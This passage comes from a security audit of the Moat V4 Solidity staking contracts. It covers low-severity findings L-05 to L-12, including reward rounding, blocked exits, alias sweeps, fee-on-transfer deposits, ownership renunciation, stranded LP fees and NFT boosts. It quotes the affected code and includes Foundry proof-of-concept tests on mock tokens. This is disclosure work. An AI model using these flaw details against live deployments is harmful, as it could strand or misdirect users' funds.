    address t = tokens[i];
    uint256 amt = owed[t][msg.sender];
    if (amt == 0) continue;
    owed[t][msg.sender] = 0;
    _rewards[t].claimed += amt;
    IERC20(t).safeTransfer(to, amt);
    emit RewardClaimed(msg.sender, t, to, amt);
}
```

## Impact

A holder can lose access to earned rewards during normal operation. If the token rejects the full transfer, the claim reverts and the same balance stays reserved. When an immutable ceiling applies to every available recipient, those rewards can remain stuck permanently ([src/MoatV4Admin.sol#L182-L194](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L182-L194)).

## Recommendation

Let holders specify how much to claim for each reward token, up to their settled balance. Reduce `owed` and increase `claimed` by the amount paid. A failed transfer should revert both updates.

## Team Response

Fixed.

# [L-05] Rounded Reward Snapshots Can Credit More Rewards Than Were Funded

## Severity

Low Risk

## Description

The Moat records a reward debt when an account or lock starts earning. This debt marks how much reward per point had already accrued. Later, the Moat subtracts that debt from the current accumulator and multiplies the difference by the holder’s points.

The accumulator is rounded down before either value is used. If more precision was discarded from the starting value than from the ending value, subtracting the two rounded values gives a larger difference than the reward that actually accrued between them. This can credit a holder for a fraction of the reward that accrued before their points started earning.

For ordinary balances, a fraction of one accumulator unit is small. With very large normalized point balances, multiplying that difference by the holder’s points can turn it into whole raw reward units. The extra units can make the total owed to holders exceed the amount funded.

## Location of Affected Code

`_segValue()` rounds down when converting the clock change into reward per point:

File: [src/MoatBase.sol#L479-L480](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L479-L480)

```solidity
acc += Math.mulDiv(rate, e.clock - s.clock, CLOCK_TO_ACC);
if (nft) accNft += Math.mulDiv(rate, e.clockNft - s.clockNft, CLOCK_TO_ACC);
```

`_checkpointWith()` calculates rewards from the difference between two values at that precision. It then stores the current accumulator as the next debt:

File: [src/MoatBase.sol#L580-L581](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L580-L581)

```solidity
uint256 earned = Math.mulDiv(pts, acc - _accountDebt[tok][account], ACC);
_accountDebt[tok][account] = acc;
```

Lock settlement also stores the rounded accumulator as debt for future calculations:

File: [src/MoatBase.sol#L688-L689](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L688-L689)

```solidity
if (earned != 0) owed[tok][holder] += earned;
_positionDebt[tok][id] = a.acc;
```

## Impact

If credited rewards exceed funding, earlier claimants can be paid while a later holder’s claim reverts because the Moat cannot cover the full balance owed. The affected holder’s claim remains recorded even though the funds available to pay it are insufficient.

If the reward token is also the staking token, an overcredited reward payment can consume part of the balance backing principal. A later unstake or lock exit can then fail. This depends on the shared balance and the order in which holders are paid.

## Recommendation

Preserve sufficient precision when recording reward debt and calculating accrual across point changes. The amount credited to a position should cover only the interval during which those points were active.

Check account rewards, lock rewards, and NFT boosts against a higher-precision model. Verify that total reward liabilities remain within funding and that reward payments preserve principal backing when both use the same token.

## Team Response

Fixed.

# [L-06] Staking-Token Transfer Limits Can Block Early Lock Exits

## Severity

Low Risk

## Description

When a holder exits a lock early, `earlyExitLock()` sends the burn portion of the penalty to `0xdEaD` before paying the holder. If both amounts are positive, the Moat must make two outgoing transfers of the staking token in one transaction.

Some compatible staking tokens allow a sender only one outgoing transfer per block or cooldown window. If the Moat is subject to that restriction, a successful penalty burn uses up its permitted transfer. The subsequent payout then reverts. Since the payout is part of the same transaction, the revert rolls back the lock closure and the burn.

The existing `lockedBurns` fallback handles a rejected penalty transfer. In this case, the penalty transfer succeeds and the holder’s payout is the transfer that fails.

## Location of Affected Code

In `MoatV4.sol`, `earlyExitLock()` sends the penalty burn before paying the holder.

File: [src/MoatV4.sol#L295-L297](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L295-L297)

```solidity
if (burnPart > 0) _burnOut(burnPart);
protocolFeesAccrued += protocolPart + fee;
_pay(paid);
```

The payout uses `safeTransfer()`, so a token rejection reverts the exit.

File: [src/MoatV4.sol#L418-L420](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L418-L420)

```solidity
function _pay(uint256 amount) private {
    if (amount != 0) stakingToken.safeTransfer(msg.sender, amount);
}
```

## Impact

A holder can lose the ability to exit early even when they are willing to pay the penalty. The failed transaction leaves the lock and its principal intact. The holder may have to wait for the lock to mature or for the Safe to enable emergency mode.

The failure requires a compatible staking token that limits the Moat’s outgoing transfers, plus an early exit with both a positive burn amount and a positive payout. A mature exit requires only one principal transfer and can succeed when the token permits it.

## Recommendation

Pay the holder before attempting the penalty burn. If the token rejects the second transfer, retain the burn amount through the existing `lockedBurns` accounting. This lets the holder complete the exit while keeping the unpaid burn amount reserved.

## Team Response

Fixed.

# [L-07] Token Aliases Can Bypass Surplus Reserve Checks

## Severity

Low Risk

## Description

`sweepSurplus()` lets the Safe recover tokens held above the amount the Moat owes. `surplusOf()` calculates those obligations using the exact token address passed to it. It reserves principal when that address matches the staking token and reserves rewards recorded under that address.

Some token designs expose more than one contract address for the same balances. If a second usable address reports and transfers the same underlying balance, it can appear to the Moat as a separate token with no obligations. The sweep calculation can then classify protected funds as surplus. Transferring through the second address reduces the balance that backs the registered asset.

## Location of Affected Code

In `MoatV4Admin.sol`, `surplusOf()` looks up liabilities by the supplied address and then reads the balance through that same address.

File: [src/MoatV4Admin.sol#L183-L193](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L183-L193)

```solidity
uint256 reserved = failedReturnTotal[token];
Reward storage r = _rewards[token];
if (r.exists) {
    reserved += r.notified - r.claimed;
    if (_undistributedFree(r)) reserved -= _undistributedNow(token, _simulate(block.timestamp), _clockPreview);
}
if (token == address(_stakingToken())) {
    reserved += _sToken().totalSupply() + totalLocked + protocolFeesAccrued + lockedBurns;
}
uint256 bal = IERC20(token).balanceOf(address(this));
return bal > reserved ? bal - reserved : 0;
```

`sweepSurplus()` transfers the calculated surplus through the address supplied by the owner.

File: [src/MoatV4Admin.sol#L178](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L178)

```solidity
IERC20(token).safeTransfer(owner(), surplus);
```

## Impact

If a usable alias shares the staking token’s balances, an owner-authorized sweep can remove funds backing stakes and locks. Holders may then encounter failed withdrawals because the Moat’s records still show their principal as owed. If the alias shares a reward token’s balances, the loss of backing affects claims for that reward token.

## Recommendation

Account for known aliases under one canonical asset identity so they share the same reserve calculation. Require surplus recovery to preserve the backing of registered staking and reward assets. If shared-balance tokens are unsupported, document that restriction and enforce it when selecting assets or approving recovery.

## Team Response

Fixed.

# [L-08] Deposits Lack a Minimum Amount Credited

## Severity

Low Risk

## Description

Pledge supports staking tokens that charge a fee on transfer. A caller specifies the gross amount to send, and the Moat uses the amount it actually receives to mint sTokens, create a lock, or mint bTokens.

The deposit functions give the caller no way to set a minimum acceptable amount. If the token’s transfer fee increases between signing and execution, the transaction can succeed with a smaller credit than the caller expected. The Moat measures the net amount correctly. The missing check is whether that amount meets the caller’s minimum.

## Location of Affected Code

In `MoatBase.sol`, `_pull()` measures the balance increase and rejects a zero receipt.

File: [src/MoatBase.sol#L797-L803](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L797-L803)

```solidity
function _pull(IERC20 token, uint256 amount) internal returns (uint256 received) {
    if (amount == 0) revert ZeroAmount();
    uint256 before = token.balanceOf(address(this));
    token.safeTransferFrom(msg.sender, address(this), amount);
    received = token.balanceOf(address(this)) - before;
    if (received == 0) revert ZeroAmount();
}
```

In `MoatV4.sol`, `burnForPoints()` uses the received amount for both the burn and the bToken mint.

File: [src/MoatV4.sol#L217-L224](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L217-L224)

```solidity
function burnForPoints(uint256 amount) external nonReentrant whenOpen(burningOff) {
    uint256 received = _pull(stakingToken, amount);
    totalBurned += received;
    _checkCaps();
    _burnOut(received);
    bToken.mint(msg.sender, received); // points added in onBalanceMove
    emit BurnedForPoints(msg.sender, received);
}
```

## Impact

A caller can spend the specified gross amount and receive fewer sTokens, lock less principal, or obtain fewer burn points than intended. The burn case is the most consequential because the caller cannot undo it after execution. The issue depends on a staking token whose transfer fee can change while a deposit is pending.

## Recommendation

Let callers specify a `minReceived` amount for staking, locking, and burning. After measuring the balance increase, revert if it falls below that minimum. Perform the check before minting receipts, creating a lock, or forwarding tokens to the burn address.

## Team Response

Fixed.

# [L-09] The Factory and FeeConfig Can Permanently Renounce Ownership

## Severity

Low Risk

## Description

The project documentation identifies the platform Safe as the owner of the factory, `FeeConfig`, and each new Moat. It states that ownership can be transferred in two steps and cannot be renounced.

The Moat core enforces this restriction. `MoatFactoryV4` and `FeeConfig` inherit `Ownable2Step` without disabling `renounceOwnership()`. The Safe can therefore set the owner of either shared contract to the zero address. Renunciation also clears any pending ownership transfer, leaving no account that can assume ownership.

## Location of Affected Code

The shared contracts inherit OpenZeppelin's ownership implementation.

File: [src/factory/MoatFactoryV4.sol#L31](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatFactoryV4.sol#L31)

```solidity
contract MoatFactoryV4 is Ownable2Step {
```

File: [src/FeeConfig.sol#L14](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/FeeConfig.sol#L14)

```solidity
contract FeeConfig is IFeeConfig, Ownable2Step {
```

The Moat core explicitly disables renunciation in `MoatBase.sol`.

File: [src/MoatBase.sol#L317-L319](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L317-L319)

```solidity
function renounceOwnership() public pure override {
    revert RenounceDisabled();
}
```

The factory passes its current owner to each new Moat.

File: [src/factory/MoatFactoryV4.sol#L129-L136](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatFactoryV4.sol#L129-L136)

```solidity
d.moat = coreDeployer.deploy(
    p.stakingToken,
    MoatV4.Roles({owner: owner(), primaryAdmin: primary, setup: address(this)}),
    feeConfig,
    MoatV4.Receipts({sToken: d.sToken, lockNFT: d.lockNFT, bToken: d.bToken}),
    p.burnMigrationRoot,
    admin
);
```

## Impact

If the Safe renounces factory ownership, every subsequent deployment through that factory reverts because a new Moat cannot be initialized with the zero address as owner. This blocks both ordinary deployments and V3 migrations through the factory.

If the Safe renounces `FeeConfig` ownership, the current fee recipient and bToken transfer whitelist become permanent for every Moat using that configuration. Existing Moats retain their individual owners and withdrawal paths. The Low rating reflects that only the Safe can trigger the lockout.

## Recommendation

Override `renounceOwnership()` in both `MoatFactoryV4` and `FeeConfig` to revert, following the restriction already enforced by `MoatBase`. Keep the existing two-step ownership transfer available for Safe rotation.

## Team Response

Fixed.

# [L-10] Holder-Indexed LP Trading Fees Become Permanently Inaccessible While Held by a Moat

## Severity

Low Risk

## Description

Some Solidly-style LP tokens, including classic Aerodrome pools, distribute trading fees separately from the underlying liquidity reserves. Fees accrue to the address holding the LP tokens and remain associated with that address until it calls `claimFees()`.

When a user stakes or locks one of these LP tokens, the Moat becomes the LP-token holder. Trading fees generated during this period are therefore credited to the Moat’s address.

When the user later exits, the protocol returns only the LP tokens. The accumulated trading fees remain credited to the Moat because they do not follow the transferred LP tokens.

The Moat has no function that calls `claimFees()` on the staking token and cannot execute arbitrary calls. The fees also remain inside the external liquidity pool, so they are absent from the Moat’s token balance and cannot be recovered through `sweepSurplus()`.

As a result, trading fees generated while the LP tokens are held by the Moat become permanently inaccessible.

This issue applies to LP tokens that:

- Track fees separately for each LP-token holder.
- Credit fees to the current holder during token transfers.
- Require the credited holder to call a claim function.
- Do not transfer accumulated fees together with the LP tokens.

## Location of Affected Code

Staking transfers the underlying LP tokens into the Moat:

File: [src/MoatV4.sol#L141-L146](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L141-L146)

```solidity
function stake(uint256 amount) external nonReentrant whenOpen(stakingOff) {
    uint256 received = _pull(stakingToken, amount);
    sToken.mint(msg.sender, received); // points added in onBalanceMove
    _checkCaps();
    emit Staked(msg.sender, received);
}
```

Unstaking returns the LP tokens without collecting any external fees attributed to the Moat:

File: [src/MoatV4.sol#L148-L155](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L148-L155)

```solidity
function unstake(uint256 amount) external nonReentrant {
    if (amount == 0) revert ZeroAmount();
    sToken.burnFrom(msg.sender, amount); // reverts if balance is too low
    uint256 fee = emergency ? 0 : _fee(amount);
    protocolFeesAccrued += fee; // R-02: no transfer to the fee recipient on the user's path
    _pay(amount - fee);
    emit Unstaked(msg.sender, amount, fee);
}
```

Locked LP tokens are also transferred into the Moat:

File: [src/MoatV4.sol#L230-L264](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L230-L264)

```solidity
function lock(uint256 amount, uint256 duration) external nonReentrant whenOpen(lockingOff) returns (uint256 id) {
    if (duration < MIN_LOCK || duration > MAX_LOCK) revert BadDuration();
    uint256 received = _pull(stakingToken, amount);
    _updateGlobal();

    // code
}
```

`_pull()` transfers the staking asset into the Moat without checking whether ownership of the asset creates separately claimable external yield:

File: [src/MoatBase.sol#L797-L803](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L797-L803)

```solidity
function _pull(IERC20 token, uint256 amount) internal returns (uint256 received) {
    if (amount == 0) revert ZeroAmount();
    uint256 before = token.balanceOf(address(this));
    token.safeTransferFrom(msg.sender, address(this), amount);
    received = token.balanceOf(address(this)) - before;
    if (received == 0) revert ZeroAmount();
}
```

## Impact

Users lose the trading fees generated by their LP tokens while those tokens are staked or locked in the Moat. The LP principal and ordinary Moat rewards remain available, but the external fee income stays credited to the Moat’s address and cannot be claimed.

The impact depends on the pool’s trading volume, the user’s LP balance, and the length of time the LP tokens remain in the Moat.

The severity is Low because the issue affects external yield from a specific LP accounting model rather than the deposited principal.

## Proof of Concept

Save the following test as `test/audit/L10_SolidlyLpFees.t.sol` and run:

```bash
forge test --match-path test/audit/L10_SolidlyLpFees.t.sol -vv
```

The test creates two equal LP positions. Alice keeps her LP tokens in her wallet, while Bob stakes his LP tokens in the Moat. After fees accrue, Alice can claim her share. Bob receives no fees after unstaking because his share remains credited to the Moat.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

contract SolidlyStyleLpToken is ERC20 {
    MockERC20 public immutable feeToken;

    uint256 public feeIndex;

    mapping(address holder => uint256 index) public holderIndex;
    mapping(address holder => uint256 amount) public claimableFees;

    constructor(MockERC20 feeToken_)
        ERC20("Volatile AMM - MOAT/WETH", "vAMM-MOAT/WETH")
    {
        feeToken = feeToken_;
    }

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }

    function addFees(uint256 amount) external {
        feeToken.mint(address(this), amount);
        feeIndex += (amount * 1e18) / totalSupply();
    }

    function claimFees() external returns (uint256 amount) {
        _updateFees(msg.sender);

        amount = claimableFees[msg.sender];

        if (amount != 0) {
            claimableFees[msg.sender] = 0;
            feeToken.transfer(msg.sender, amount);
        }
    }

    function earnedFees(address holder) external view returns (uint256) {
        uint256 pending =
            (balanceOf(holder) * (feeIndex - holderIndex[holder])) / 1e18;

        return claimableFees[holder] + pending;
    }

    function _updateFees(address holder) internal {
        uint256 balance = balanceOf(holder);

        if (balance == 0) {
            holderIndex[holder] = feeIndex;
            return;
        }

        uint256 indexDelta = feeIndex - holderIndex[holder];
        holderIndex[holder] = feeIndex;

        if (indexDelta != 0) {
            claimableFees[holder] += (balance * indexDelta) / 1e18;
        }
    }

    function _update(address from, address to, uint256 amount)
        internal
        override
    {
        _updateFees(from);
        _updateFees(to);

        super._update(from, to, amount);
    }
}

contract L10_SolidlyLpFeesTest is Test {
    address safe = makeAddr("platformSafe");
    address project = makeAddr("project");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    MockERC20 feeToken;
    SolidlyStyleLpToken lpToken;
    MoatV4 moat;

    function setUp() public {
        vm.warp(1_000 days);

        ProtocolDeploy.Protocol memory protocol =
            ProtocolDeploy.deploy(safe, makeAddr("feeRecipient"));

        feeToken = new MockERC20("Wrapped Ether", "WETH", 18);
        lpToken = new SolidlyStyleLpToken(feeToken);

        MoatFactoryV4.Params memory parameters;
        parameters.stakingToken = address(lpToken);

        vm.prank(project);
        moat = MoatV4(protocol.factory.deployMoat(parameters).moat);

        lpToken.mint(alice, 1_000e18);
        lpToken.mint(bob, 1_000e18);

        vm.startPrank(bob);
        lpToken.approve(address(moat), type(uint256).max);
        moat.stake(1_000e18);
        vm.stopPrank();
    }

    function test_StakedLpFeesRemainCreditedToTheMoat() public {
        lpToken.addFees(20e18);

        assertEq(lpToken.earnedFees(alice), 10e18);
        assertEq(lpToken.earnedFees(address(moat)), 10e18);

        vm.prank(alice);
        uint256 aliceClaimed = lpToken.claimFees();

        vm.prank(bob);
        moat.unstake(1_000e18);

        vm.prank(bob);
        uint256 bobClaimed = lpToken.claimFees();

        assertEq(aliceClaimed, 10e18);
        assertEq(bobClaimed, 0);
        assertEq(lpToken.earnedFees(address(moat)), 10e18);

        assertEq(
            feeToken.balanceOf(address(moat)),
            0,
            "fees are held by the external LP contract"
        );

        vm.prank(safe);
        vm.expectRevert();
        MoatV4Admin(address(moat)).sweepSurplus(address(feeToken));
    }
}
```

Expected result:

```text
[PASS] test_StakedLpFeesRemainCreditedToTheMoat()
```

## Recommendation

Document that LP tokens with separate holder-indexed fee accounting are incompatible as direct Moat staking tokens.

If these LP tokens must be supported, use a dedicated adapter that claims the external fees and attributes them to the users whose LP tokens generated them. The adapter should prevent later stakers or unrelated point holders from receiving fees earned before they entered.

## Team Response

Acknowledged.

# [L-11] Approved Collections Can Leave Permanent Boosts After Removing NFTs From Escrow

## Severity

Low Risk

## Description

The boost module makes two promises:

- "Escrow (not a balanceOf check) means a boost can never outlive the NFT changing hands." (contract NatSpec)
- `unstake()`: "Always available to the staker."

Both assume that a token in escrow stays there. Some collections can move or re-issue a token without its holder's consent:

- names that expire and can be registered again (ENS's registrar burns the old token and mints it to the new registrant);
- NFTs with an admin clawback;
- bridged NFTs whose bridge can burn them.

When that happens to a staked token:

- `unstake()` reverts, because the module can't transfer a token it no longer holds. Nothing else removes the stake record, so the boost in the Moat stays.
- The token's new owner can never stake it: `stake()` refuses an id that already has a stake record (R-18).

## Location of Affected Code

File: [src/NftBoostModule.sol#L14-L18](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/NftBoostModule.sol#L14-L18)

```solidity
/// @title NftBoostModule
/// @notice Holds boost NFTs in escrow and tells its Moat each account's NFT boost. The boost applies to
///         the account's Moat points: sTokens, bTokens and the locks it has attached in the Moat.
///         Escrow (not a balanceOf check) means a boost can never outlive the NFT changing hands.
///         Boost per collection is recorded at stake time, so later setting changes apply to new stakes only.
```

File: [src/NftBoostModule.sol#L73-L104](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/NftBoostModule.sol#L73-L104)

```solidity
function stake(address collection, uint256 tokenId) external nonReentrant {
    // code
    if (stakes[collection][tokenId].owner != address(0)) revert NotAllowed(); // R-18: never overwrite a stake
    // code
}

/// Always available to the staker.
function unstake(address collection, uint256 tokenId) external nonReentrant {
    Stake memory s = stakes[collection][tokenId];
    if (s.owner != msg.sender) revert NotStaker();
    delete stakes[collection][tokenId];
    uint16 total = accountBps[msg.sender] - s.bps;
    accountBps[msg.sender] = total;
    moat.setNftBoost(msg.sender, total);
    IERC721(collection).transferFrom(address(this), msg.sender, tokenId);
    emit BoostUnstaked(msg.sender, collection, tokenId, s.bps);
}
```

## Impact

The staker keeps the boost for good without the NFT, and it dilutes every other holder. In the PoC, with +50%, Alice receives 1,500 of a drop against Bob's 1,000 for the same stake. The new owner can never use the NFT here.

The issue requires the primary admin to approve a collection that can remove or reissue escrowed NFTs. Other holders can be diluted indefinitely, so Low severity is appropriate.

## Proof of Concept

1. An ENS-style collection, where names expire and can be registered again, is listed at +50%.
2. Alice stakes name 1, and she and Bob each stake 1,000.
3. The name expires; after the grace period Carol registers it, which burns the token in the module and mints it to her.
4. Alice still has `nftBps` 5,000, her `unstake()` reverts, and Carol's `stake()` reverts with `NotAllowed`.
5. A drop the next day pays Alice 1.5 times Bob's share.

Save the file below as `test/audit/L11_StaleBoost.t.sol` and run:

```bash
forge test --match-path test/audit/L11_StaleBoost.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";
import {ERC721} from "@openzeppelin/contracts/token/ERC721/ERC721.sol";
import {NftBoostModule} from "../../src/NftBoostModule.sol";

/// ENS-style registrar: a name expires; after a grace period anyone can register it again, which burns the
/// old token wherever it is held and mints it to the new registrant (as ENS's BaseRegistrarImplementation).
contract ExpiringNames is ERC721 {
    uint256 public constant GRACE = 90 days;
    mapping(uint256 => uint256) public expiries;

    constructor() ERC721("Names", "NAME") {}

    function register(uint256 id, address to, uint256 duration) external {
        require(expiries[id] + GRACE < block.timestamp, "not available");
        expiries[id] = block.timestamp + duration;
        if (_ownerOf(id) != address(0)) _burn(id);
        _mint(to, id);
    }

    function ownerOf(uint256 id) public view override returns (address) {
        require(expiries[id] > block.timestamp, "expired");
        return super.ownerOf(id);
    }
}

/// [L-11] NftBoostModule: "Escrow ... means a boost can never outlive the NFT changing hands." A collection
/// that can take a token out of escrow leaves a stake record nobody can clear: the staker keeps the boost
/// and cannot unstake, and the token's new owner can never stake it.
contract L11_StaleBoostTest is Base {
    function test_L15_BoostOutlivesNftReMintedByItsCollection() public {
        NftBoostModule mod = new NftBoostModule(address(moat));
        ExpiringNames names = new ExpiringNames();
        vm.startPrank(owner);
        A().setNftBoostModule(address(mod));
        mod.setCollection(address(names), 5_000);
        A().setNftBoostOn(true);
        vm.stopPrank();

        names.register(1, alice, 365 days);
        vm.startPrank(alice);
        names.approve(address(mod), 1);
        mod.stake(address(names), 1);
        moat.stake(1_000e18);
        vm.stopPrank();
        _stake(bob, 1_000e18);

        vm.warp(block.timestamp + 365 days + 91 days); // expired and past the grace period
        names.register(1, carol, 365 days); // carol owns the name now; the module no longer does
        assertEq(names.ownerOf(1), carol);

        (uint16 bps,) = moat.accountBoost(alice);
        assertEq(bps, 5_000, "alice keeps +50%");
        (address staker,) = mod.stakes(address(names), 1);
        assertEq(staker, alice, "stale stake record");

        vm.prank(alice);
        vm.expectRevert();
        mod.unstake(address(names), 1); // the module cannot return what it no longer holds

        vm.startPrank(carol);
        names.approve(address(mod), 1);
        vm.expectRevert(NftBoostModule.NotAllowed.selector);
        mod.stake(address(names), 1); // R-18 guard: this id can never be staked again
        vm.stopPrank();

        // Alice's boost keeps diluting everyone else.
        _notify(2_500e18, 1 days);
        vm.warp(block.timestamp + 1 days);
        uint256 a = _claimAll(alice, _noIds());
        uint256 b = _claimAll(bob, _noIds());
        emit log_named_uint("alice (no longer holds the NFT)", a);
        emit log_named_uint("bob                           ", b);
        assertApproxEqRel(a, (b * 3) / 2, 1e15, "alice still earns 1.5x bob");
    }
}
```

Output:

```text
[PASS] test_L15_BoostOutlivesNftReMintedByItsCollection()
Logs:
  alice (no longer holds the NFT): 1499999999999999999998
  bob                           : 999999999999999999999
```

## Recommendation

- Add a permissionless `clearStale(collection, tokenId)`. When `ownerOf(tokenId)` is no longer the module, or reverts, it removes the stake and its bps through `setNftBoost()`.
- Let `unstake()` skip the NFT transfer in the same case, so the staker can always remove the boost.
- Document that collections whose tokens can leave escrow must not be listed.

## Team Response

Fixed.

# [L-12] Another Moat's Lockup NFT Can Be Listed as a Boost Collection, Permanently Stranding the Lock's Rewards in the Boost Module

## Severity

Low Risk

**Impact: Medium.** Every reward a lock earns while escrowed in another Moat's boost module is lost for good, with no
recovery path for anyone. Principal is not affected.

**Likelihood: Low.** The primary admin of another Moat must list Moat A's Lockup NFT as a boost collection, and a
holder must stake their lock into it.

## Description

Each Moat has an `NftBoostModule` that escrows NFTs from listed collections and gives the staker an NFT boost in that
Moat. R-06 found that listing a Moat's **own** Lockup NFT strands that lock's rewards in the module, and fixed it by
refusing `moat.lockNFT()` in `setCollection()`. The check compares only with the module's own Moat, so the Lockup NFT
of **any other** Moat is accepted, and the same stranding happens across Moats.

When a holder of Moat A stakes their lock in Moat B's module:

1. **Moat A treats the module as the lock's holder.** `_holderOf(id)` is the attached account, or else the NFT owner.
   While the module holds the NFT, the real owner cannot claim the lock's rewards (`NotPositionOwner`).
2. **The unstake credits the escrow period to the module.** `unstake()` moves the NFT from the module back to the
   holder. Before it moves, `MoatLockNFT._update()` calls `onLockTransfer(id, from = module)`, which settles everything
   the lock earned while escrowed into `owed[token][module]` in Moat A.
3. **Nothing can ever move it.** `NftBoostModule` has no function that calls Moat A. Moat A's emergency push skips the
   module (a contract with no recipient), and `sweepSurplus()` cannot touch it, because `owed` is reserved.

The rewards are not paid, not redistributed and not recoverable.

The listing needs no role in Moat A. The factory is permissionless, so the primary admin of any Moat can list Moat
A's Lockup NFT, including a stranger who deploys a Moat for this purpose. Moat A's admins cannot undo it, and the
Safe can delist it but cannot release a lock already escrowed. No attacker is needed either: the README's migration
section expects a project to run a second Moat on the same token, and listing the old Moat's Lockup NFTs as a boost
("bring your lock, get +25%") is a natural incentive.

This is not the accepted marketplace-escrow case in `docs/AUDIT.md` §10 ("lock rewards earned while a Lockup NFT
sits in a marketplace escrow are settled to the escrow contract"). The boost module is the protocol's own contract,
deployed by the factory for every Moat, and the protocol already treats this exact behaviour as a bug (R-06). The
R-06 fix is incomplete: it does not cover the Lockup NFTs the factory deploys for every other Moat.

## Location of Affected Code

The R-06 check in `setCollection()` covers only this module's own Moat:

File: [src/NftBoostModule.sol#L57-L63](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/NftBoostModule.sol#L57-L63)

```solidity
function setCollection(address collection, uint16 bps) external onlyManager {
    if (bps > HARD_CAP_BPS) revert BadBps();
    // R-06: Lockup NFTs are attached in the Moat itself, never staked here.
    if (collection == moat.lockNFT()) revert NotAllowed();
    collectionBps[collection] = bps;
    emit CollectionSet(collection, bps);
}
```

`stake()` accepts any listed collection:

File: [src/NftBoostModule.sol#L73-L75](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/NftBoostModule.sol#L73-L75)

```solidity
function stake(address collection, uint256 tokenId) external nonReentrant {
    uint16 bps = collectionBps[collection];
    if (bps == 0) revert NotAccepted();
```

Every holder-to-holder transfer of a Lockup NFT settles the lock to `from` first:

File: [src/MoatLockNFT.sol#L73-L81](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatLockNFT.sol#L73-L81)

```solidity
function _update(address to, uint256 id, address auth) internal override returns (address) {
    address from = _ownerOf(id);
    if (from != address(0) && to != address(0) && msg.sender != address(moat)) {
        // Only attachLock puts a lock into the Moat; a plain transfer there would strand it.
        if (to == address(moat)) revert NotAuthorized();
        moat.onLockTransfer(id, from);
    }
    return super._update(to, id, auth);
}
```

...which credits the escrow period to the module:

File: [src/MoatV4.sol#L303-L307](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L303-L307)

```solidity
function onLockTransfer(uint256 id, address from) external {
    if (msg.sender != address(lockNFT)) revert NotAuthorized();
    _updateGlobal();
    _settlePositionFor(id, from);
}
```

`_settlePositionFor()` adds what the lock earned to `owed[tok][holder]`, here the module:

File: [src/MoatBase.sol#L688](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L688)

```solidity
if (earned != 0) owed[tok][holder] += earned;
```

The module is the lock's holder while it escrows the NFT:

File: [src/MoatBase.sol#L627-L630](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L627-L630)

```solidity
function _holderOf(uint256 id) internal view returns (address h) {
    h = attachedTo[id];
    if (h == address(0)) h = _lockNFT().ownerOf(id);
}
```

## Impact

- **Permanent loss of yield.** Every reward a lock earns while escrowed in another Moat's boost module is lost: not
  paid, not redistributed, not recoverable. The loss grows with the lock's size, its multiplier (up to 5x) and the
  escrow time; a 5x lock that is the Moat's only position loses the whole stream.
- **The boost is a net loss.** In the migration scenario, a +25% boost in Moat B earns 555.56 RWD while the lock
  loses 5,000 RWD in Moat A: a net loss of **4,444.44 RWD**.
- **No recovery, even in emergency.** The Safe cannot sweep it (reserved as `owed`), the emergency push skips the
  module, and the module has no claim path.
- **The funder's rewards are locked too.** The stranded amount stays in Moat A's balance for good, reserved as
  `notified - claimed`. It cannot be redistributed to other holders or returned to the project that funded it.
  Other holders of Moat A are not harmed: they receive exactly their own share.
